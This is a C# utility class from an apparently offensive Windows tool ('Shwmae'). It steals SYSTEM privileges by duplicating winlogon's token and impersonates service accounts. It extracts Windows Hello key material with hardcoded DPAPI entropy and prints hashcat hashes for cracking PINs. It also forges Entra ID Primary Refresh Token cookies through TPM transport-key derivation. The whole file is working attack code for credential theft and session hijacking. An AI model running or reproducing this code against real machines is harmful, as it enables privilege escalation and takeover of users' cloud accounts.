using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Security.Principal;
using System.Text;
using System.Text.RegularExpressions;
using DPAPI;
using JWT;
using JWT.Algorithms;
using JWT.Builder;
using Microsoft.Win32;
using Newtonsoft.Json;
using NtCoreLib;
using NtCoreLib.Security.Authorization;
using NtCoreLib.Security.Token;
using NtCoreLib.Utilities.Token;
using NtCoreLib.Win32;
using NtCoreLib.Win32.Service;
using OktaTerrify.Signers;
using Shwmae.Ngc;
using Shwmae.Ngc.Interface.Protectors;
using Tpm2Lib;

namespace Shwmae {
    public static class Utils {

        public class EntraIdentity {
            public string Idp;
            public string Email;
            public string TenantId;
        }

        public class RequireStruct<T> where T : struct { }
        public class RequireClass<T> where T : class { }

        public static string Base64Url(byte[] data) {
            char[] padding = { '=' };
            return Convert.ToBase64String(data).TrimEnd(padding).Replace('+', '-').Replace('/', '_');
        }

        public static byte[] Base64Url(string data) {
            string incoming = data.Replace('_', '/').Replace('-', '+');
            switch (data.Length % 4) {
                case 2: incoming += "=="; break;
                case 3: incoming += "="; break;
            }
            return Convert.FromBase64String(incoming);            
        }

        public static string StripQuotes(string str) {
            return str.Substring(1, str.Length - 2);
        }

        public static string Hex(this byte[] ba, bool upper = false) {
            StringBuilder hex = new StringBuilder(ba.Length * 2);

            foreach (byte b in ba)
                if (upper)
                    hex.AppendFormat($"{b:X2}");
                else
                    hex.AppendFormat($"{b:x2}");

            return hex.ToString();
        }

        public static byte[] FromHex(this string hex) {

            byte[] raw = new byte[hex.Length / 2];
            for (int i = 0; i < raw.Length; i++) {
                raw[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16);
            }
            return raw;
        }

        public static string Repeat(this string text, uint n) {
            return string.Concat(Enumerable.Repeat(text, (int)n));        
        }

        public static byte[] ToBytes<T>(this T obj, RequireStruct<T> ignore = null) where T : struct {
            return ToNative(obj);
        } 

        public static byte[] ToBytes<T>(this T obj, RequireClass<T> ignore = null) where T : class {
            return ToNative(obj);
        }

        public static T ToStructure<T>(this IntPtr ptr)  {
            return Marshal.PtrToStructure<T>(ptr);
        }

        static byte[] ToNative(object obj) {
            var result = new byte[Marshal.SizeOf(obj)];
            GCHandle h = GCHandle.Alloc(result, GCHandleType.Pinned);
            Marshal.StructureToPtr(obj, h.AddrOfPinnedObject(), false);
            h.Free();
            return result;
        }

        public static EntraIdentity ParseEntraKey(string name) {
 
            var match = Regex.Match(name, "(.*)/(.*)/(.*)");

            if (match.Success) {
                return new EntraIdentity() {
                    Idp = match.Groups[1].Value,
                    TenantId = match.Groups[2].Value,
                    Email = match.Groups[3].Value,
                };
            }

            throw new FormatException($"Value {name} does not look like an Entra key name");
        }

        public static byte[] AesDecrypt(byte[] encData, byte[] key, byte[] iv, CipherMode cipherMode = CipherMode.CBC) {
            using (var aes = new AesManaged()) {
                aes.IV = iv;
                aes.Key = key;
                aes.Mode = cipherMode;

                using (MemoryStream ms = new MemoryStream()) {
                    using (CryptoStream cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Write)) {
                        cs.Write(encData, 0, encData.Length);
                        cs.FlushFinalBlock();
                        return ms.ToArray();
                    }
                }
            }
        }

        static NtToken DuplicateProcessToken(NtProcess process) {

            var result = process.OpenToken(TokenAccessRights.Duplicate | TokenAccessRights.GenericRead, false);

            if (result.IsSuccess)
                return result.Result.DuplicateToken(SecurityImpersonationLevel.Impersonation);
            else {
                Console.WriteLine($"[!] Failed to open process token {process.Name} ({process.ProcessId}) ");
                return null;
            }
        }

        static NtToken GetSystem(string user, bool throwException = false) {

            NtToken result;

            if (!NtToken.EnableEffectivePrivilege(TokenPrivilegeValue.SeDebugPrivilege) || !NtToken.EnableEffectivePrivilege(TokenPrivilegeValue.SeImpersonatePrivilege)) {
                if (throwException)
                    throw new UnauthorizedAccessException("[!] Failed to get privileges when trying to gain SYSTEM");

                return null;         
            }

            var systemToken = DuplicateProcessToken(NtProcess.GetProcesses(ProcessAccessRights.DupHandle | ProcessAccessRights.QueryInformation).First(p => p.Name.Equals("winlogon.exe", StringComparison.OrdinalIgnoreCase)));

            if (user != "SYSTEM") {
                using (var ctx = systemToken.Impersonate()) {
                    if (user == "Ngc") {
                        var ngcServiceSid = NtCoreLib.Security.NtSecurity.GetServiceSid("NgcCtnrSvc");
                        result = NtProcess.GetProcesses(ProcessAccessRights.MaximumAllowed)
                            .Select(p => p.OpenToken())
                            .Where(t => t.User.Sid == KnownSids.LocalService &&
                                t.Groups.Any(g => g.Sid == ngcServiceSid))
                            .Select(t => t.DuplicateToken(SecurityImpersonationLevel.Impersonation))
                            .FirstOrDefault();

                        if (result == null)
                            throw new InvalidOperationException("Could not find a running NgcCtnrSvc LocalService token");
                    } else if (user == "LocalService") {
                        result = NtProcess.GetProcesses(ProcessAccessRights.MaximumAllowed)
                            .Where(p => p.OpenToken().User.Sid == KnownSids.LocalService)
                            .Select(p => DuplicateProcessToken(p))
                            .Where(t => t != null)
                            .First();
                    } else if (user == "NetworkService") {
                        result = NtProcess.GetProcesses(ProcessAccessRights.MaximumAllowed)
                            .Where(p => p.OpenToken().User.Sid == KnownSids.NetworkService)
                            .Select(p => DuplicateProcessToken(p))
                            .Where(t => t != null)
                            .First();
                    } else {
                        throw new ArgumentException("Only SYSTEM, LocalService or NetworkService can be used");
                    }
                }
            } else {
                result = systemToken;
            }

            return result;
        }

        public static ThreadImpersonationContext Impersonate(string impersonate) {

            if (impersonate == null)
                throw new ArgumentNullException(nameof(impersonate));

            NtToken impersonateToken;
            string[] systemAccounts = new string[] { "SYSTEM", "LocalService", "NetworkService", "Ngc" };

            //We need to load assemblies that are triggered under impersonation because
            //often the DLL's might be in a location where the impersonated user doesn't
            //have read access
            Assembly.Load("JWT");
            Assembly.Load("System.Text.Json");
            Assembly.Load("System.Memory");
            Assembly.Load("Microsoft.Bcl.AsyncInterfaces");
            Assembly.Load("System.Threading.Tasks.Extensions");
            Assembly.Load("System.Text.Encodings.Web");
            Assembly.Load("System.Buffers");
            Assembly.Load("System.Collections.Immutable");
            Assembly.Load("Dahomey.Cbor");
            Assembly.Load("Newtonsoft.Json");
            Assembly.Load("TSS.Net");

            impersonateToken = GetSystem(impersonate);
            if (impersonateToken != null) {
                var impersonationContext = impersonateToken.Impersonate();
                return impersonationContext;
            } else {
                return null;
            }
        }
        public static string GetWinHelloHash(CNGKey cngKey, IMasterKeyProvider masterKeyProvider) {

            var masterKey = masterKeyProvider.GetMasterKey(cngKey.KeyBlob.PrivateKey.GuidMasterKey);
            byte[] dpapiKey = null;

            if(masterKey == null) {
                throw new CryptographicException($"Master key with ID {cngKey.KeyBlob.PrivateKey.GuidMasterKey} not found");
            }

            masterKey.Decrypt(dpapiKey);
         
            var privatePropertiesBlob = cngKey.KeyBlob.PrivateProperties.Decrypt(masterKey.Key,
                                                         Encoding.UTF8.GetBytes("6jnkd5J3ZdQDtrsu\0"));

            byte[] entropy = Encoding.UTF8.GetBytes("xT5rZW5qVVbrvpuA\0");

            if (privatePropertiesBlob.Length > 0) {
                var privateProperties = CNGProperty.Parse(new BinaryReader(new MemoryStream(privatePropertiesBlob)), (uint)privatePropertiesBlob.Length);
                var uiPolicy = privateProperties.FirstOrDefault(p => p.Name == "UI Policy");

                if (!uiPolicy.Equals(default)) {
                    var flags = BitConverter.ToInt32(uiPolicy.Value, 4);

                    if ((flags & 0x3) >= 1) {

                        var saltProp = privateProperties.FirstOrDefault(p => p.Name == "NgcSoftwareKeyPbkdf2Salt");
                        var roundsProp = privateProperties.FirstOrDefault(p => p.Name == "NgcSoftwareKeyPbkdf2Round");

                        if (default(CNGProperty).Equals(saltProp) || default(CNGProperty).Equals(roundsProp)) {

                           // if (pin == null) {
                           //     Console.WriteLine("[!] Key is protected with PIN/Password, specify with --pin argument");
                           // } else {
                           //     entropy = entropy.Concat(SHA512.Create().ComputeHash(new MemoryStream(Encoding.Unicode.GetBytes(pin)))).ToArray();
                            //}

                        } else {

                            var rounds = BitConverter.ToInt32(roundsProp.Value, 0);
                            //if (pin == null) {
                            string hashcatHash = $"$WINHELLO$*{(AlgId)cngKey.KeyBlob.PrivateKey.HashAlgo}*{rounds}*{saltProp.Value.Hex()}*{cngKey.KeyBlob.PrivateKey.Signature.Hex()}*{masterKey.Key.Hex()}*{cngKey.KeyBlob.PrivateKey.HMAC.Hex()}*{cngKey.KeyBlob.PrivateKey.Blob.Hex()}*{entropy.Hex()}";
                            if (cngKey.PinLength == 0)
                                Console.WriteLine("[!] Key is protected with a complex PIN, specify with --pin argument or you can crack with hashcat hash below");
                            else
                                Console.WriteLine($"[!] Key is protected with a {cngKey.PinLength} digit PIN, specify with --pin argument or you can crack with hashcat hash below with the mask {"?d".Repeat(cngKey.PinLength)}");

                            return hashcatHash;

                            //} else {
                            //    entropy = entropy.Concat(SharpDPAPI.Crypto.PinToEntropy(pin, rounds, saltProp.Value)).ToArray();
                            //}
                        }
                    };
                }
            }

            return null;

        }
        public static dynamic ResponseToObject(HttpResponseMessage response) {
            return JsonConvert.DeserializeObject<dynamic>(response.Content.ReadAsStringAsync().GetAwaiter().GetResult());
        }

        public static string GetChallenge(string tenantId) {

            var tokenURL = $"https://login.microsoftonline.com/{tenantId}/oauth2/token";
            var httpClient = new HttpClient();
            var response = httpClient.PostAsync(tokenURL,
                new FormUrlEncodedContent(new KeyValuePair<string, string>[] { new KeyValuePair<string, string>("grant_type", "srv_challenge") }))
                .Result.Content.ReadAsStringAsync().Result;

            var obj = JsonConvert.DeserializeObject<dynamic>(response);
            return obj.Nonce;
        }

        public static string CreatePRTCookie(string nonce, string prt, byte[] ctx, byte[] secret = null) {

            var builder = JwtBuilder.Create()
                          .AddHeader("ctx", Convert.ToBase64String(ctx))
                          .AddHeader("kdf_ver", 2)

                          .AddClaim("request_nonce", nonce)
                          .AddClaim("is_primary", "true")
                          .AddClaim("refresh_token", prt);


            if (secret == null) {
                return builder.WithAlgorithm(new NoneAlgorithm())
                        .Encode();
            } else {
                return builder.WithAlgorithm(new HMACSHA256Algorithm())
                        .WithSecret(secret)
                        .Encode();
            }
        }   

        public static byte[] GetDerivedKeyFromSessionKey(string tenantId, byte[] ctx, byte[] jwt, byte[] encryptedKey) {
            var sha256 = SHA256.Create();
            var ctxv2 = sha256.ComputeHash(ctx.Concat(jwt).ToArray());
            return GetDerivedKeyFromSessionKey(tenantId, ctxv2, encryptedKey);
        }

        public static byte[] GetDerivedKeyFromSessionKey(string tenantId, byte[] ctx, byte[] encryptedKey) {

            SECURITY_STATUS status;

            using (var transportKey = GetTransportKey(tenantId, "login.windows.net")) {

                if ((status = NgcInterop.NCryptImportKey(transportKey.ProviderHandle, transportKey.Handle, "OpaqueTransport", IntPtr.Zero, out var derivationKey, encryptedKey, (uint)encryptedKey.Length, 0)) != SECURITY_STATUS.ERROR_SUCCESS) {
                    throw new CryptographicException($"Failed to import transport key: 0x{status:x}");
                }

                byte[] derivedKey = new byte[32];

                unsafe {

                    var buffers = new NCryptBuffer[] {
                        new NCryptBuffer (BufferType.KDF_LABEL, Encoding.UTF8.GetBytes("AzureAD-SecureConversation")),
                        new NCryptBuffer (BufferType.KDF_CONTEXT, ctx),
                        new NCryptBuffer (BufferType.KDF_HASH_ALGORITHM, Encoding.Unicode.GetBytes("SHA256\0"))
                    };

                    fixed (NCryptBuffer* buffAddress = &buffers[0]) {
                        var desc = NCryptBufferDesc.Create();
                        desc.cBuffers = buffers.Length;
                        desc.pBuffers = buffAddress;

                        if ((status = NgcInterop.NCryptKeyDerivation(derivationKey, &desc, derivedKey, derivedKey.Length, out var written, 0)) != SECURITY_STATUS.ERROR_SUCCESS) {
                            throw new CryptographicException($"Failed to derive session key for ctx {ctx.Hex()}: 0x{status:x}");
                        }

                        return derivedKey;
                    }
                }
            }
        }

        public static string GeneratePRTCookie(dynamic prt, string tenantId) {

            var nonce = GetChallenge(tenantId);
            var ctx = new byte[24];
            new Random().NextBytes(ctx);

            var sessionKey = prt["session_key_jwe"].ToString();
            var sessionKeyPart = Utils.Base64Url(sessionKey.Split(new char[] { '.' })[1]);

            using (var impCtx = Utils.Impersonate("SYSTEM")) {
                var jwt = CreatePRTCookie(nonce, (string)prt["refresh_token"], ctx);
                var secret = GetDerivedKeyFromSessionKey(tenantId, ctx, Utils.Base64Url(jwt.Split('.')[1]), sessionKeyPart);
                return CreatePRTCookie(nonce, (string)prt["refresh_token"], ctx, secret);
            }
        }

        public static CngKey GetTransportKey(string tenantId, string idp) {
            var idpHash = new SHA256Managed().ComputeHash(Encoding.Unicode.GetBytes(idp)).Hex();
            var tenantHash = new SHA256Managed().ComputeHash(Encoding.Unicode.GetBytes(tenantId)).Hex();
            var deviceTransportKey = Registry.LocalMachine.OpenSubKey($@"SYSTEM\CurrentControlSet\Control\Cryptography\Ngc\KeyTransportKey\PerDeviceKeyTransportKey\{idpHash}\{tenantHash}", false);                                       
            var keyName = (string)deviceTransportKey.GetValue("TpmKeyTransportKeyName");        
            return CngKey.Open(keyName, new CngProvider("Microsoft Platform Crypto Provider"));
        }

        public static string GeneratatePRTRequestJWT(string username, string password, RSACng deviceKey, X509Certificate2 deviceCert, string requestNonce) {

            var dateTimeProvider = new UtcDateTimeProvider();
            var algorithm = new CngRSAAlgorithm(deviceKey);

            return JwtBuilder.Create()
                .AddHeader("typ", "JWT")
                .AddHeader("x5c", Convert.ToBase64String(deviceCert.Export(X509ContentType.Cert)))
                .AddHeader("kdf_ver", 2)

                .AddClaim("request_nonce", requestNonce)
                .AddClaim("scope", "openid aza ugs")
                .AddClaim("win_ver", "10.0.22621.2792")
                .AddClaim("grant_type", "password")
                .AddClaim("username", username)
                .AddClaim("password", password)
                .AddClaim("group_sids", new string[] { })
                .AddClaim("client_id", "38aa3b87-a06d-4817-b275-7a316988d93b")

                .WithAlgorithm(algorithm)
                .WithDateTimeProvider(dateTimeProvider)
                .WithSecret(new byte[0])
                .Encode();
        }

        public static byte[] DecryptRecoveryKey(string recoveryKey, string accessToken) {

            var credURL = $"https://cred.microsoft.com/unprotectsecret/v1";
            var httpClient = new HttpClient();

            if (!recoveryKey.StartsWith("eyJ0e")) {
                //ESS recovery key is additionally wrapped in Base64
                recoveryKey = Encoding.Unicode.GetString(Convert.FromBase64String(recoveryKey));
            }

            httpClient.DefaultRequestHeaders.Accept.Add(new MediaTypeWithQualityHeaderValue("application/json"));
            httpClient.DefaultRequestHeaders.Authorization = new AuthenticationHeaderValue("Bearer", accessToken);

            var result = httpClient.PostAsync(credURL,
                new StringContent($@"{{""protectedSecret"":""{recoveryKey}""}}", Encoding.UTF8, "application/json")).GetAwaiter().GetResult();

            if (!result.IsSuccessStatusCode) {
                var errorObject = ResponseToObject(result);
                throw new HttpRequestException($"Request to decrypt recovery key failed: {(int)result.StatusCode} ({errorObject.errorMessage})");
            }

            return Convert.FromBase64String((string)ResponseToObject(result).secret);
        }
    }   
}
